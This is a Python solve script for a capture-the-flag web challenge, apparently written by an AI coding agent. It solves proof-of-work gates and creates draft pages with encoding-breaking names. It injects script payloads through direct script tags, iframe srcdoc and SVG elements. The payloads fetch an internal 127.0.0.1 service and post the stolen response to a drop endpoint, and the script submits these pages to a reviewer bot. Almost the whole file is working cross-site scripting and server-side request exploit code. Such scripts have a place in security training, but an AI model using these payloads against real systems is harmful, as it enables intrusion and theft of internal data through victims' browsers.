#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import html
import http.cookiejar
import json
import re
import ssl
import struct
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = "https://nhnc-whale.whale-tw.com"
CHALLENGE = "xdd"
CTX = ssl.create_default_context()
COOKIE_JAR = http.cookiejar.CookieJar()
API_OPENER = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(COOKIE_JAR),
    urllib.request.HTTPSHandler(context=CTX),
)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


HTTP_OPENER = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=CTX))


def api(path: str, method: str = "GET", obj: dict | None = None, timeout: int = 30) -> tuple[int, dict, str]:
    data = None
    headers = {"User-Agent": "codex08-remote-browser-diff"}
    if obj is not None:
        data = json.dumps(obj).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with API_OPENER.open(req, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(2_000_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(2_000_000).decode("utf-8", "replace")


def http(url: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 30) -> tuple[int, dict, bytes]:
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with HTTP_OPENER.open(req, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(2_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(2_000_000)


def has_leading_zero_bits(digest: bytes, bits: int) -> bool:
    full = bits // 8
    if any(digest[i] != 0 for i in range(full)):
        return False
    rest = bits % 8
    return True if rest == 0 else (digest[full] >> (8 - rest)) == 0


def solve_pow(token: str, bits: int) -> dict:
    start = time.time()
    nonce = 0
    while True:
        digest = hashlib.sha256(f"{token}:{nonce}".encode()).digest()
        if has_leading_zero_bits(digest, bits):
            return {"token": token, "nonce": str(nonce), "attempts": nonce + 1, "seconds": time.time() - start, "digest_hex": digest.hex()}
        nonce += 1


def extract_urls(instance: dict) -> dict:
    urls: dict[str, str] = {}
    for key, value in instance.items():
        if isinstance(value, str) and value.startswith(("http://", "https://")):
            urls[key] = value
    for key in ["connections", "ports", "urls", "services"]:
        value = instance.get(key)
        if isinstance(value, list):
            for idx, item in enumerate(value):
                if not isinstance(item, dict):
                    continue
                label = str(item.get("label") or item.get("name") or item.get("port") or f"{key}{idx}")
                for vv in item.values():
                    if isinstance(vv, str) and vv.startswith(("http://", "https://")):
                        urls[label] = vv
    return urls


def list_instances() -> tuple[int, list, str]:
    status, _headers, body = api("/api/instances", timeout=20)
    if status != 200:
        return status, [], body
    try:
        return status, json.loads(body).get("instances", []), body
    except json.JSONDecodeError:
        return status, [], body


def start_instance(report: dict) -> dict:
    status, headers, body = api("/api/pow", "POST", {"challenge": CHALLENGE})
    report["pow_response"] = {"status": status, "body": body[:1000], "set_cookie_seen": "Set-Cookie" in headers}
    if status != 200:
        raise RuntimeError(f"pow failed {status} {body[:300]}")
    challenge = json.loads(body)
    pow_solution = solve_pow(challenge["token"], int(challenge["difficulty_bits"]))
    report["pow_solution"] = {k: pow_solution[k] for k in ["attempts", "seconds", "digest_hex"]}
    report["cookie_count"] = len(COOKIE_JAR)

    start_out: dict = {}

    def post_start() -> None:
        try:
            s, _h, b = api(
                "/api/instances",
                "POST",
                {"challenge": CHALLENGE, "pow": {"token": pow_solution["token"], "nonce": pow_solution["nonce"]}},
                timeout=240,
            )
            start_out["start_response"] = {"status": s, "body": b[:3000]}
        except Exception as exc:
            start_out["start_exception"] = {"type": type(exc).__name__, "message": str(exc)}

    thread = threading.Thread(target=post_start, daemon=True)
    thread.start()
    chosen = None
    start_time = time.time()
    while time.time() - start_time < 190:
        status_i, instances, raw = list_instances()
        xdd_instances = [
            inst for inst in instances
            if inst.get("challenge_id") == CHALLENGE or inst.get("challenge") == CHALLENGE or inst.get("name") == CHALLENGE
        ]
        report.setdefault("polls", []).append({"t": round(time.time() - start_time, 1), "status": status_i, "count": len(instances), "xdd_count": len(xdd_instances), "raw": raw[:1500]})
        if xdd_instances:
            chosen = xdd_instances[0]
            break
        if not thread.is_alive():
            break
        time.sleep(5)
    thread.join(timeout=1)
    report.update(start_out)
    if chosen is None and "start_response" in start_out and start_out["start_response"]["status"] == 200:
        try:
            chosen = json.loads(start_out["start_response"]["body"])
        except json.JSONDecodeError:
            pass
    if chosen is None:
        raise RuntimeError("no running xdd instance after start; start_out=" + json.dumps(start_out)[:800])
    report["instance"] = chosen
    return chosen


def delete_instance(instance: dict) -> dict:
    iid = instance.get("id") or instance.get("instance_id")
    if not iid:
        return {"status": None, "body": "no instance id"}
    status, _headers, body = api("/api/instances/" + urllib.parse.quote(str(iid)), "DELETE", timeout=30)
    return {"status": status, "body": body[:1000]}


def raw_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def create_raw_view(web: str, markup: str, label: str) -> str:
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(raw_name()).encode(),
        b"memo=",
        b"slot=codex32-" + urllib.parse.quote(label).encode(),
    ])
    status, headers, resp = http(web.rstrip("/") + "/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"}, timeout=30)
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {label}: status={status} loc={loc!r} body={resp[:200]!r}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def read_drop(web: str, slot: str) -> str:
    status, _headers, body = http(web.rstrip("/") + "/drop.php?" + urllib.parse.urlencode({"slot": slot}), timeout=30)
    if status != 200:
        return f"HTTP {status}"
    text = body.decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", text, re.S | re.I)
    return html.unescape(m.group(1)) if m else ""


def get_review_ticket(review: str) -> str:
    status, _headers, body = http(review.rstrip("/") + "/", timeout=30)
    if status != 200:
        raise RuntimeError(f"review GET failed {status}")
    m = re.search(r'name="ticket" value="([^"]+)"', body.decode("utf-8", "replace"))
    if not m:
        raise RuntimeError("ticket missing")
    return html.unescape(m.group(1))


def solve_stamp(ticket: str, zeros: int = 5) -> dict:
    start = time.time()
    stamp = 0
    target = "0" * zeros
    while True:
        s = str(stamp)
        digest = hashlib.sha256(f"{ticket}:{s}".encode()).hexdigest()
        if digest.startswith(target):
            return {"stamp": s, "attempts": stamp + 1, "seconds": time.time() - start, "digest": digest}
        stamp += 1


def submit_review(review: str, internal_url: str) -> dict:
    ticket = get_review_ticket(review)
    solved = solve_stamp(ticket, 5)
    body = urllib.parse.urlencode({"ticket": ticket, "stamp": solved["stamp"], "url": internal_url}).encode()
    status, _headers, resp = http(review.rstrip("/") + "/", body, {"Content-Type": "application/x-www-form-urlencoded"}, timeout=30)
    return {"status": status, "body": resp.decode("utf-8", "replace")[:500], "stamp": solved}


def js(slot: str, marker: str) -> str:
    q = urllib.parse.quote(slot)
    return (
        "fetch('http://127.0.0.1:9100/archive/receipt')"
        ".then(r=>r.text())"
        f".then(t=>fetch('/drop.php?slot={q}',{{method:'POST',body:{json.dumps(marker + ':')}+t}}))"
        f".catch(e=>fetch('/drop.php?slot={q}',{{method:'POST',body:'ERR:'+e}}))"
    )


def main() -> int:
    marker = "codex32r" + str(int(time.time()))
    report: dict = {"marker": marker, "results": []}
    instance = None
    try:
        instance = start_instance(report)
        urls = extract_urls(instance)
        web = urls.get("web") or urls.get("Web")
        review = urls.get("review") or urls.get("Review")
        if not web or not review:
            raise RuntimeError("missing web/review urls: " + json.dumps(urls))
        report["urls"] = {"web": web, "review": review}

        source_slot = "codex32_remote_external_source"
        source_svg = (
            '<svg xmlns="http://www.w3.org/2000/svg"><g id="x">'
            f"<script>{js(source_slot, marker)}</script>"
            "</g></svg>"
        )
        source_loc = create_raw_view(web, source_svg, "external-source")
        report["external_source"] = source_loc
        cases = [
            ("direct-script", "codex32_remote_direct", f"<script>{js('codex32_remote_direct', marker)}</script>"),
            ("srcdoc-script", "codex32_remote_srcdoc", '<iframe srcdoc="' + html.escape(f"<script>{js('codex32_remote_srcdoc', marker)}</script>", quote=True) + '"></iframe>'),
            ("inline-svg-script", "codex32_remote_inline_svg", f'<svg xmlns="http://www.w3.org/2000/svg"><script>{js("codex32_remote_inline_svg", marker)}</script></svg>'),
            ("external-svg-use", source_slot, f'<svg xmlns="http://www.w3.org/2000/svg"><use href="{source_loc}#x"></use></svg>'),
        ]
        for label, slot, markup in cases:
            loc = create_raw_view(web, markup, label)
            internal = "http://127.0.0.1:8080" + loc
            before = read_drop(web, slot)
            review_result = submit_review(review, internal)
            time.sleep(16)
            after = read_drop(web, slot)
            report["results"].append({"label": label, "slot": slot, "location": loc, "internal_url": internal, "before": before, "review": review_result, "after": after})
            if "NHNC{" in after:
                break
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
    finally:
        if instance is not None:
            report["delete_response"] = delete_instance(instance)
        (ROOT / "32_remote_reviewer_browser_diff_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
        lines = ["# remote reviewer browser diff probe", f"marker={marker}"]
        if "urls" in report:
            lines.append("urls=" + json.dumps(report["urls"], sort_keys=True))
        if "exception" in report:
            lines.append("exception=" + json.dumps(report["exception"], sort_keys=True))
        for row in report.get("results", []):
            maybe = " FLAG?" if "NHNC{" in row.get("after", "") else ""
            lines.append(f"{row['label']}: review_status={row['review']['status']} after={row['after']!r}{maybe}")
        lines.append("delete=" + json.dumps(report.get("delete_response"), sort_keys=True))
        (ROOT / "32_remote_reviewer_browser_diff_probe.out").write_text("\n".join(lines) + "\n")
        print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
